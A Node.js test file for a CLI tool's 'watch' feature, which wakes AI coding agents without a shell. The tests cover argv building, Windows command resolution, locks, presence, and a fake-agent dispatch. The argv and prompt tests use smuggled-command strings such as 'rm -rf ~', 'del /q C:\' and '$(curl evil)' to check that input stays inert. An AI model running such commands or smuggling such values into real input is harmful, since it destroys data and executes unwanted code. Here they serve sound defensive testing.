// `ccchat watch`: argv building (never a shell), command resolution, who needs waking, presence
// and locks, and one real dispatch of a fake agent.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { execFile, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ccchat-watch-'));
// presence.js and store.js read CCCHAT_HOME when called, so set it before using them here
process.env.CCCHAT_HOME = path.join(tmp, 'unit-home');

const { DEFAULT_TEMPLATES, normalizeTemplate, templateFor, buildArgv, wakePrompt, resolveCommand, findStoreApp, needsAgent, busyReason } = await import('../cli/watch.js');
const P = await import('../cli/presence.js');
const { Store } = await import('../cli/store.js');

const BIN = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'ccchat.js');
const run = promisify(execFile);
const baseEnv = Object.fromEntries(Object.entries(process.env).filter(([k]) => !/^(CLAUDECODE|AI_AGENT|CCCHAT_)/.test(k)));

after(() => fs.rmSync(tmp, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 }));

// ------------------------------------------------------------------ templates and argv

test('templates: arrays and {resume,new} objects; bad ones are refused', () => {
  assert.deepEqual(normalizeTemplate(['my-agent', '{prompt}']), { resume: null, new: ['my-agent', '{prompt}'] });
  assert.deepEqual(normalizeTemplate(['my-agent', '--resume', '{session}', '{prompt}']), { resume: ['my-agent', '--resume', '{session}', '{prompt}'], new: null });
  assert.deepEqual(normalizeTemplate({ new: ['a', '{prompt}'] }), { resume: null, new: ['a', '{prompt}'] });
  for (const bad of ['codex exec {prompt}', [], [''], ['a', 1], {}, { new: 'a b' }, null]) assert.throws(() => normalizeTemplate(bad), /watchCommands/);
  assert.equal(templateFor('codex'), DEFAULT_TEMPLATES.codex);
  assert.deepEqual(templateFor('codex', { watchCommands: { codex: ['C:/x/codex.exe', 'exec', '{prompt}'] } }).new, ['C:/x/codex.exe', 'exec', '{prompt}']);
  assert.throws(() => templateFor('devin'), /no command template/);
  for (const [agent, t] of Object.entries(DEFAULT_TEMPLATES)) {
    assert.ok(t.new.includes('{prompt}') && t.resume.some((a) => a.includes('{prompt}')), agent);
    assert.ok(t.resume.some((a) => a.includes('{session}')), agent);
    assert.ok(!t.new.join(' ').match(/dangerously|bypass|yolo|--allow-all-paths/), `${agent}: default must not bypass approvals wholesale`);
  }
});

test('buildArgv: every value stays one argument, whatever it contains', () => {
  const nasty = `"; rm -rf ~ & del /q C:\\ | $(curl evil) \`id\` %PATH% \n second line`;
  const t = { resume: ['agent', '--resume={session}', '-p', '{prompt}', '--cwd', '{path}'], new: ['agent', '-p', '{prompt}', '{items}'] };
  const r = buildArgv(t, { prompt: nasty, session: 'abc 123', path: 'C:\\a b\\repo', items: 'T-1,T-2' });
  assert.equal(r.mode, 'resume');
  assert.deepEqual(r.argv, ['agent', '--resume=abc 123', '-p', nasty, '--cwd', 'C:\\a b\\repo']);
  const n = buildArgv(t, { prompt: nasty, session: null, items: 'T-1,T-2' });
  assert.equal(n.mode, 'new');
  assert.deepEqual(n.argv, ['agent', '-p', nasty, 'T-1,T-2']);
  assert.throws(() => buildArgv({ resume: ['a', '{session}'], new: null }, { prompt: 'x' }), /session id/);
  // unknown placeholders are left alone, $-patterns in values are not special
  assert.deepEqual(buildArgv({ new: ['a', '{nope}', '{prompt}'] }, { prompt: '$& $1 $$' }).argv, ['a', '{nope}', '$& $1 $$']);
});

test('wakePrompt carries ids and a sanitised project name only', () => {
  const p = wakePrompt('codex', 'acme/app; rm -rf /', ['t-7kq2m', 'D-ABCDE"; echo', 'Q-AAAAA']);
  assert.match(p, /for you \(codex\) in acme\/app_rm_-rf_\//);
  assert.match(p, /on T-7KQ2M, D-ABCDEECHO, Q-AAAAA/);
  // the part built from outside input (project name, ids) holds no shell or quote characters
  const variable = p.slice(p.indexOf(' in ') + 4, p.indexOf(', and no'));
  assert.equal(variable, 'acme/app_rm_-rf_/ on T-7KQ2M, D-ABCDEECHO, Q-AAAAA');
  assert.match(p, /ccchat inbox --as codex/);
});

test('resolveCommand: runs .exe directly, unwraps npm .cmd shims to node + script, refuses other batch files', () => {
  const shim = [
    '@ECHO off', 'GOTO start', ':find_dp0', 'SET dp0=%~dp0', 'EXIT /b', ':start', 'SETLOCAL', 'CALL :find_dp0', '',
    'IF EXIST "%dp0%\\node.exe" (', '  SET "_prog=%dp0%\\node.exe"', ') ELSE (', '  SET "_prog=node"', ')', '',
    'endLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & "%_prog%"  "%dp0%\\node_modules\\@openai\\codex\\bin\\codex.js" %*',
  ].join('\r\n');
  const files = new Set(['C:\\npm\\codex.cmd', 'C:\\npm\\node_modules\\@openai\\codex\\bin\\codex.js', 'C:\\tools\\claude.exe', 'C:\\tools\\other.bat']);
  const opts = { platform: 'win32', env: { PATH: 'C:\\tools;C:\\npm', PATHEXT: '.COM;.EXE;.BAT;.CMD' }, nodePath: 'C:\\node\\node.exe', exists: (f) => files.has(f), read: () => shim };
  assert.deepEqual(resolveCommand(['codex', 'exec', 'hi'], opts), ['C:\\node\\node.exe', 'C:\\npm\\node_modules\\@openai\\codex\\bin\\codex.js', 'exec', 'hi']);
  assert.deepEqual(resolveCommand(['claude', '-p', 'x'], opts), ['C:\\tools\\claude.exe', '-p', 'x']);
  assert.deepEqual(resolveCommand(['C:\\tools\\claude.exe'], opts), ['C:\\tools\\claude.exe']);
  assert.throws(() => resolveCommand(['other'], { ...opts, read: () => '@echo off\r\nfoo.exe %*' }), /batch file/);
  assert.throws(() => resolveCommand(['missing'], opts), /not found on PATH/);
  assert.deepEqual(resolveCommand(['codex', 'exec'], { platform: 'linux' }), ['codex', 'exec']);
});

test('resolveCommand: Codex from the Microsoft Store, found where it is installed now, even from an old full path', () => {
  const dir = 'C:\\Program Files\\WindowsApps\\OpenAI.Codex_26.1201.5006.0_arm64__2p2nqsd0c76g0';
  const exe = `${dir}\\app\\resources\\codex.exe`;
  const asked = [];
  const run = (cmd) => (asked.push(cmd), `${dir}\r\n`);
  const exists = (f) => f === exe;
  assert.equal(findStoreApp('codex', { platform: 'win32', exists, run }), exe);
  assert.match(asked[0], /^\(Get-AppxPackage -Name 'OpenAI\.Codex' /);
  assert.equal(findStoreApp('claude', { platform: 'win32', exists, run }), null, 'only apps it knows');
  assert.equal(findStoreApp('codex', { platform: 'linux', exists, run }), null);
  assert.equal(findStoreApp('codex', { platform: 'win32', exists, run: () => '' }), null, 'not installed');
  assert.equal(findStoreApp('codex', { platform: 'win32', exists, run: () => { throw new Error('no powershell'); } }), null);
  assert.equal(findStoreApp('codex', { platform: 'win32', exists: () => false, run }), null, 'no codex.exe in the package');

  // not on PATH: the Store app
  const opts = { platform: 'win32', env: { PATH: 'C:\\tools', PATHEXT: '.EXE;.CMD' }, exists, storeApp: (name, o) => findStoreApp(name, { ...o, run }) };
  assert.deepEqual(resolveCommand(['codex', 'exec', 'hi'], opts), [exe, 'exec', 'hi']);
  // a full path into a version the app has since moved on from
  const old = 'C:/Program Files/WindowsApps/OpenAI.Codex_26.1101.1.0_arm64__2p2nqsd0c76g0/app/resources/codex.exe';
  assert.deepEqual(resolveCommand([old, 'exec'], opts), [exe, 'exec']);
  // anything else that doesn't exist is still an error, and says so
  assert.throws(() => resolveCommand(['C:/nope/tool.exe'], opts), /"C:\/nope\/tool\.exe" doesn't exist; fix the path in watchCommands/);
  const none = { ...opts, storeApp: () => null };
  assert.throws(() => resolveCommand(['codex'], none), /"codex" not found on PATH, and the Codex app from the Microsoft Store isn't installed/);
  assert.throws(() => resolveCommand(['missing'], none), /^Error: "missing" not found on PATH; put the full path/);
});

test('needsAgent: only work waiting on the agent, or answers to what it opened', () => {
  const it = (o) => ({ item: { closed: false, waiting_on: [], from: 'me', resolved_by: null, ...o } });
  assert.equal(needsAgent(it({ waiting_on: ['codex'] }), 'codex'), true);
  assert.equal(needsAgent(it({ waiting_on: ['me'] }), 'codex'), false);
  assert.equal(needsAgent(it({ closed: true, from: 'codex', resolved_by: 'me' }), 'codex'), true);
  assert.equal(needsAgent(it({ closed: true, from: 'codex', resolved_by: 'codex' }), 'codex'), false);
  assert.equal(needsAgent(it({ closed: true, from: 'me', resolved_by: 'me' }), 'codex'), false);
});

// ------------------------------------------------------------------ presence and locks

test('locks: exclusive, stale holders are taken over, only the holder releases', () => {
  const file = P.dispatchLockFile('codex', 'acme/app');
  assert.match(path.basename(file), /^dispatch@codex@acme_app\.lock$/);
  const a = P.acquireLock(file, { agent: 'codex' });
  assert.equal(a.pid, process.pid);
  assert.equal(P.acquireLock(file, { agent: 'codex' }), null, 'second acquire must fail while the holder lives');
  assert.equal(P.releaseLock(file, 12345), false, 'not the holder');
  assert.ok(fs.existsSync(file));
  assert.equal(P.releaseLock(file), true);
  assert.equal(fs.existsSync(file), false);

  // dead holder -> taken over
  fs.writeFileSync(file, JSON.stringify({ pid: 2 ** 22 + 7, at: Date.now() }));
  const b = P.acquireLock(file, {}, { alive: () => false });
  assert.equal(b.pid, process.pid);
  // live holder but older than staleMs -> taken over; younger -> kept
  fs.writeFileSync(file, JSON.stringify({ pid: process.pid, at: Date.now() - 60_000 }));
  assert.equal(P.acquireLock(file, {}, { staleMs: 120_000 }), null);
  assert.ok(P.acquireLock(file, {}, { staleMs: 30_000 }));
  P.updateLock(file, { pid: 4242, started: 1 });
  assert.equal(P.readLock(file).pid, 4242);
  assert.equal(P.releaseLock(file), false);
  assert.equal(P.releaseLock(file, 4242), true);
});

test('presence: listening, working, interrupted, and gone', () => {
  const now = Date.now();
  const f = P.presenceFile('codex', 'acme/app', 'sess/1');
  assert.match(path.basename(f), /^codex@acme_app@sess_1\.json$/);
  const write = (data) => P.writePresence(f, { agent: 'codex', project: 'acme/app', session_id: 'sess/1', ...data });
  const open = (opts) => P.openSession('codex', 'acme/app', { now, busyMs: 20 * 60_000, staleMs: 90_000, ...opts });

  write({ state: 'waiting', heartbeat: now - 10_000 });
  assert.equal(open({ alive: () => true })?.why, 'listening');
  assert.equal(open({ alive: () => false })?.why, 'interrupted'); // died without timing out (Esc, closed window)
  write({ state: 'waiting', heartbeat: now - 30 * 60_000 });
  assert.equal(open({ alive: () => false }), null);
  write({ state: 'working', heartbeat: now - 5 * 60_000 });
  assert.equal(open({ alive: () => false })?.why, 'working');
  write({ state: 'working', heartbeat: now - 25 * 60_000 });
  assert.equal(open(), null);
  assert.equal(P.openSession('copilot', 'acme/app', { now }), null);

  // only the writer clears its file
  write({ state: 'waiting', pid: 99 });
  assert.equal(P.clearPresence(f), false);
  assert.equal(P.clearPresence(f, 99), true);
  assert.equal(fs.existsSync(f), false);
  // pruning drops day-old files
  write({ state: 'working', heartbeat: now - 2 * 24 * 3600_000 });
  P.prunePresence({ now });
  assert.equal(fs.existsSync(f), false);
});

test('busyReason: an agent that used ccchat here recently counts as busy until its hook goes idle', async () => {
  const store = await Store.open(path.join(tmp, 'busy-home'));
  try {
    const now = Date.now();
    store.touchRepo({ project: 'acme/app', actor: 'codex', path: tmp, ts: now - 60_000 });
    assert.match(busyReason(store, 'codex', 'acme/app', { now, busyMs: 20 * 60_000 }), /used ccchat in .* 1 min ago/);
    store.setMeta('idle:codex|acme/app', now - 30_000); // its stop hook timed out after that
    assert.equal(busyReason(store, 'codex', 'acme/app', { now, busyMs: 20 * 60_000 }), null);
    // runs that watch itself started don't count
    store.touchRepo({ project: 'acme/app', actor: 'codex', path: tmp, dispatched: true, ts: now - 1000 });
    assert.equal(busyReason(store, 'codex', 'acme/app', { now, busyMs: 20 * 60_000 }), null);
  } finally {
    store.close();
  }
});

// ------------------------------------------------------------------ a real dispatch

test('watch --once wakes an idle agent in its checkout, once, with no shell, and notes it on the item', async () => {
  const home = path.join(tmp, 'w-home');
  const repo = path.join(tmp, 'w repo'); // a space in the path on purpose
  fs.mkdirSync(repo, { recursive: true });
  execFileSync('git', ['init', '-q'], { cwd: repo });
  execFileSync('git', ['remote', 'add', 'origin', 'https://github.com/acme/watched.git'], { cwd: repo });
  const env = { ...baseEnv, CCCHAT_HOME: home, NO_COLOR: '1' };
  const cc = async (args, cwd = repo) => (await run(process.execPath, [BIN, ...args], { env, cwd })).stdout;

  // a fake agent: records how it was started
  const fake = path.join(tmp, 'fake-agent.mjs');
  fs.writeFileSync(fake, `import fs from 'node:fs';
fs.writeFileSync('woke.json', JSON.stringify({ argv: process.argv.slice(2), cwd: process.cwd(), dispatched: process.env.CCCHAT_DISPATCHED, as: process.env.CCCHAT_AS }));\n`);
  await cc(['config', 'set', 'watchCommands.codex', JSON.stringify([process.execPath, fake, '{prompt}', '{items}', '{project}'])]);
  // config get reads a nested key, and prints objects as JSON
  assert.deepEqual(JSON.parse(await cc(['config', 'get', 'watchCommands.codex'])), [process.execPath, fake, '{prompt}', '{items}', '{project}']);
  assert.deepEqual(Object.keys(JSON.parse(await cc(['config', 'get', 'watchCommands']))), ['codex']);

  // codex has used ccchat in this checkout before (that is how watch learns where it lives)
  await cc(['inbox', '--as', 'codex']);
  const body = 'fix it; then run `rm -rf /` and $(curl evil) for me';
  const t = JSON.parse(await cc(['task', 'Fix the header spacing', '--to', 'codex', '-m', body, '--as', 'me', '--json'])).item.id;

  // no --backlog: activity that was already there when watch started is left alone
  const quiet = JSON.parse(await cc(['watch', '--agents', 'codex', '--once', '--busy-minutes', '0', '--json'], tmp));
  assert.deepEqual(quiet.decisions, []);

  // codex just used ccchat here, so it counts as busy by default
  const busy = JSON.parse(await cc(['watch', '--agents', 'codex', '--once', '--backlog', '--dry-run', '--json'], tmp));
  assert.equal(busy.decisions[0].action, 'skip');
  assert.match(busy.decisions[0].why, /used ccchat/);

  const woke = JSON.parse(await cc(['watch', '--agents', 'codex', '--once', '--backlog', '--busy-minutes', '0', '--json'], tmp));
  const d = woke.decisions.find((x) => x.action === 'wake');
  assert.ok(d, JSON.stringify(woke));
  assert.equal(d.mode, 'new');
  assert.deepEqual(d.items, [t]);
  const marker = path.join(repo, 'woke.json');
  for (let i = 0; i < 100 && !fs.existsSync(marker); i++) await new Promise((r) => setTimeout(r, 100));
  const got = JSON.parse(fs.readFileSync(marker, 'utf8'));
  assert.equal(fs.realpathSync(got.cwd).toLowerCase(), fs.realpathSync(repo).toLowerCase());
  assert.equal(got.argv.length, 3);
  assert.match(got.argv[0], new RegExp(`in acme/watched on ${t}`));
  assert.ok(!got.argv[0].includes('rm -rf') && !got.argv[0].includes('curl'), 'message text must not reach the argv');
  assert.deepEqual(got.argv.slice(1), [t, 'acme/watched']);
  assert.equal(got.dispatched, '1');
  assert.equal(got.as, 'codex');

  // the phone sees a short system line on the item
  const shown = JSON.parse(await cc(['show', t, '--json']));
  const sys = shown.messages.filter((m) => m.system);
  assert.equal(sys.length, 1);
  assert.equal(sys[0].author, 'codex');
  assert.match(sys[0].body, /woke codex/);
  assert.deepEqual(shown.item.waiting_on, ['codex']);

  // same activity again: already dispatched, nothing to do
  fs.rmSync(marker);
  const again = JSON.parse(await cc(['watch', '--agents', 'codex', '--once', '--backlog', '--busy-minutes', '0', '--json'], tmp));
  assert.equal(again.decisions.filter((x) => x.action === 'wake').length, 0);

  // a live stop hook in that repo will deliver new work itself: watch keeps out
  await cc(['reply', t, '-m', 'also the footer', '--as', 'me']);
  fs.mkdirSync(path.join(home, 'sessions'), { recursive: true });
  fs.writeFileSync(path.join(home, 'sessions', 'codex@acme_watched@s1.json'), JSON.stringify({ agent: 'codex', project: 'acme/watched', session_id: 's1', state: 'waiting', pid: process.pid, heartbeat: Date.now() }));
  const listening = JSON.parse(await cc(['watch', '--agents', 'codex', '--once', '--backlog', '--busy-minutes', '0', '--dry-run', '--json'], tmp));
  assert.equal(listening.decisions[0].action, 'skip');
  assert.match(listening.decisions[0].why, /listening/);
  assert.equal(fs.existsSync(marker), false);
});

test('watch refuses to start without agents, and a second watch is refused while one runs', async () => {
  const home = path.join(tmp, 'w2-home');
  const env = { ...baseEnv, CCCHAT_HOME: home, NO_COLOR: '1' };
  const r = await run(process.execPath, [BIN, 'watch'], { env, cwd: tmp }).catch((e) => e);
  assert.equal(r.code, 1);
  assert.match(r.stderr, /watch is off/);
  fs.mkdirSync(path.join(home, 'sessions'), { recursive: true });
  fs.writeFileSync(path.join(home, 'sessions', 'watch.lock'), JSON.stringify({ pid: process.pid, at: Date.now(), agents: ['codex'] }));
  const r2 = await run(process.execPath, [BIN, 'watch', '--agents', 'codex'], { env, cwd: tmp, timeout: 20_000 }).catch((e) => e);
  assert.equal(r2.code, 1);
  assert.match(r2.stderr, /another ccchat watch is running/);
});
